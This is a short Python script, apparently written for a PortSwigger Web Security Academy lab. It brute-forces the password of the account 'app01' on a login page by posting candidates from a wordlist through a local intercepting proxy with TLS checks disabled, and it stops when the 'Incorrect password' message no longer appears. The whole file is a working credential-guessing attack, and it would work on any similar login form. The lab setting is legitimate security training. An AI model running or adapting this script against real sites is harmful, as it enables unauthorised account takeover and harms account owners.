import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}

with open('username.txt', 'r') as username:
    usernames = [line.strip() for line in username]

def bruteforce(url, usernames):
    for username in usernames:
        response = requests.post(url, proxies=proxies, data={
            'username': 'app01',
            'password': username
        }, verify=False)
        print(f"trying the password: {username}")
        if not "Incorrect password" in response.text:
            print(f"password found: {username}")
            break

url = 'https://0a7f001d0454d067816e0dd9008c00e7.web-security-academy.net/login'

bruteforce(url, usernames)